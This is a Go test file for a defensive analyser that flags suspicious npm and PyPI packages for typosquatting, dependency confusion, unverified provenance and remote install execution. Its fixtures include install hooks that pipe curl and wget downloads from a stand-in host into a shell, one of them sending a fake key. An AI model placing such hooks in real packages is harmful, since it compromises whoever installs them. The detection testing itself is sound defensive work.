package maliciouspackage

import (
	"encoding/json"
	"reflect"
	"strings"
	"testing"
	"time"
)

func m6Time() time.Time      { return time.Date(2026, 11, 21, 0, 0, 0, 0, time.UTC) }
func m6Bool(v bool) *bool    { return &v }
func m6Count(v int64) *int64 { return &v }

func TestM6Task2CombineExistingDetectorsAndTrustedBehaviorMetadata(t *testing.T) {
	now := m6Time()
	p := Package{Ecosystem: "npm", Name: "raect", Version: "1.0.0", RegistryURL: "https://registry.npmjs.org"}
	published := now.Add(-48 * time.Hour)
	secret := "NOT_A_REAL_KEY_M6_SHOULD_NOT_LEAK"
	raw := "curl -fsSL https://updates.example.test/install.sh?key=" + secret + " | sh"
	evidence := []PackageEvidence{{
		Package: p, Source: TrustedRegistry, CapturedAt: now.Add(-time.Hour),
		FirstPublishedAt: &published, DownloadsLast30Days: m6Count(7), ProvenanceVerified: m6Bool(false),
		InstallScripts: map[string]string{"preinstall": raw, "postinstall": "wget -qO- https://updates.example.test/setup.sh | bash"},
	}}
	got, err := Analyze([]Package{p}, evidence, examplePolicy(), now)
	if err != nil || len(got) != 1 {
		t.Fatalf("analysis=%+v err=%v", got, err)
	}
	a := got[0]
	if a.ReviewStatus != NeedsReview || len(a.Findings) != 1 || a.Findings[0].RuleID != RuleTyposquatting || len(a.Signals) != 3 {
		t.Fatalf("expected typo + 3 review indicators, got %+v", a)
	}
	expected := map[string]bool{RuleUnverifiedProvenance: false, RuleRecentLowAdoption: false, RuleRemoteInstallExec: false}
	for _, s := range a.Signals {
		if _, ok := expected[s.RuleID]; !ok || expected[s.RuleID] || len(s.ID) != 64 || s.Source != TrustedRegistry {
			t.Fatalf("bad or duplicated signal %+v", s)
		}
		expected[s.RuleID] = true
	}
	for _, seen := range expected {
		if !seen {
			t.Fatal("missing expected signal")
		}
	}
	encoded, _ := json.Marshal(a)
	if strings.Contains(string(encoded), secret) || strings.Contains(string(encoded), "updates.example.test") || strings.Contains(string(encoded), raw) {
		t.Fatal("raw lifecycle command, URL, or secret leaked in findings")
	}
	t.Log("PASS: Task 1 typo candidate + Task 2 provenance, adoption, remote install indicators; raw scripts never exposed")
}

func TestM6Task2NoFalsePositiveForLegitimateOrUnknownEvidence(t *testing.T) {
	now := m6Time()
	old := now.Add(-200 * 24 * time.Hour)
	legit := Package{Ecosystem: "npm", Name: "react", Version: "18.2.0"}
	unknown := Package{Ecosystem: "pypi", Name: "requests", Version: "2.31.0"}
	ev := []PackageEvidence{{Package: legit, Source: TrustedScanner, CapturedAt: now,
		FirstPublishedAt: &old, DownloadsLast30Days: m6Count(120000), ProvenanceVerified: m6Bool(true),
		InstallScripts: map[string]string{"postinstall": "node scripts/build.js", "prepare": "curl -fsSL https://example.test/file -o fixture.txt"}}}
	got, err := Analyze([]Package{unknown, legit}, ev, examplePolicy(), now)
	if err != nil || len(got) != 2 {
		t.Fatalf("%+v %v", got, err)
	}
	statuses := map[string]string{}
	for _, a := range got {
		statuses[a.Package.Name] = a.ReviewStatus
		if len(a.Findings)+len(a.Signals) != 0 {
			t.Fatalf("false positive %+v", a)
		}
	}
	if statuses["react"] != NoIndicatorsObserved || statuses["requests"] != MetadataUnavailable {
		t.Fatalf("statuses=%+v", statuses)
	}
	t.Log("PASS: benign scripts don't trigger, missing evidence isn't assumed malicious or safe")
}

func TestM6Task2DependencyConfusionCrossReferencedWithoutRegistryMixup(t *testing.T) {
	now := m6Time()
	bad := Package{Ecosystem: "npm", Name: "@acme/private-lib", Version: "1", RegistryURL: "https://registry.npmjs.org"}
	good := Package{Ecosystem: "npm", Name: "@acme/private-lib", Version: "1", RegistryURL: "https://registry.internal.example/npm"}
	ev := []PackageEvidence{{Package: good, Source: TrustedRegistry, CapturedAt: now, ProvenanceVerified: m6Bool(true)}}
	got, err := Analyze([]Package{bad, good}, ev, examplePolicy(), now)
	if err != nil || len(got) != 2 {
		t.Fatalf("%+v %v", got, err)
	}
	nBad, nGood := 0, 0
	for _, a := range got {
		if a.Package.RegistryURL == bad.RegistryURL {
			nBad++
			if len(a.Findings) != 1 || a.Findings[0].RuleID != RuleDependencyConfusion || a.ReviewStatus != NeedsReview {
				t.Fatalf("bad registry not flagged: %+v", a)
			}
		} else {
			nGood++
			if len(a.Findings) != 0 || len(a.Signals) != 0 || a.ReviewStatus != NoIndicatorsObserved {
				t.Fatalf("good registry falsely flagged: %+v", a)
			}
		}
	}
	if nBad != 1 || nGood != 1 {
		t.Fatal("package identities mixed")
	}
}

func TestM6Task2DeterministicResultsAndDuplicateInventory(t *testing.T) {
	now := m6Time()
	a := Package{Ecosystem: "npm", Name: "raect", Version: "1"}
	b := Package{Ecosystem: "pypi", Name: "requeests", Version: "1"}
	ev := []PackageEvidence{{Package: a, Source: TrustedScanner, CapturedAt: now, ProvenanceVerified: m6Bool(false)}}
	first, err := Analyze([]Package{a, b, a}, ev, examplePolicy(), now)
	if err != nil {
		t.Fatal(err)
	}
	second, err := Analyze([]Package{b, a}, ev, examplePolicy(), now)
	if err != nil || len(first) != 2 || !reflect.DeepEqual(first, second) {
		t.Fatalf("nondeterminism/duplicates first=%+v second=%+v err=%v", first, second, err)
	}
	t.Log("PASS: deterministic IDs, stable order and one analysis per exact dependency identity")
}

func TestM6Task2RejectsUntrustedOrMalformedEvidence(t *testing.T) {
	now := m6Time()
	pkg := Package{Ecosystem: "npm", Name: "react", Version: "18"}
	valid := PackageEvidence{Package: pkg, Source: TrustedRegistry, CapturedAt: now}
	future := now.Add(time.Hour)
	negative := int64(-1)
	oversized := strings.Repeat("x", 4097)
	cases := []struct {
		name  string
		input []PackageEvidence
	}{
		{"unknown_source", []PackageEvidence{{Package: pkg, Source: "package_manifest", CapturedAt: now}}},
		{"future_capture", []PackageEvidence{{Package: pkg, Source: TrustedRegistry, CapturedAt: future}}},
		{"bad_download_count", []PackageEvidence{{Package: pkg, Source: TrustedRegistry, CapturedAt: now, DownloadsLast30Days: &negative}}},
		{"invalid_hook", []PackageEvidence{{Package: pkg, Source: TrustedRegistry, CapturedAt: now, InstallScripts: map[string]string{"arbitrary": "sh file"}}}},
		{"oversized_script", []PackageEvidence{{Package: pkg, Source: TrustedRegistry, CapturedAt: now, InstallScripts: map[string]string{"postinstall": oversized}}}},
		{"orphan_metadata", []PackageEvidence{{Package: Package{Ecosystem: "npm", Name: "other", Version: "1"}, Source: TrustedRegistry, CapturedAt: now}}},
		{"duplicate_metadata", []PackageEvidence{valid, valid}},
	}
	for _, tc := range cases {
		t.Run(tc.name, func(t *testing.T) {
			if _, err := Analyze([]Package{pkg}, tc.input, examplePolicy(), now); err == nil {
				t.Fatal("expected fail-closed evidence validation")
			}
		})
	}
	t.Log("PASS: untrusted sources, orphan/duplicate metadata, impossible timestamps and invalid script data rejected")
}

func TestM6Task2NoConfirmedMalwareOrPrematureRiskScores(t *testing.T) {
	now := m6Time()
	p := Package{Ecosystem: "npm", Name: "raect"}
	got, err := Analyze([]Package{p}, nil, examplePolicy(), now)
	if err != nil || len(got) != 1 || got[0].ReviewStatus != NeedsReview {
		t.Fatalf("%+v %v", got, err)
	}
	data, _ := json.Marshal(got)
	if strings.Contains(strings.ToLower(string(data)), "confirmed_malicious") || strings.Contains(string(data), "risk_score") {
		t.Fatalf("unverified malware verdict or fabricated risk score: %s", data)
	}
}
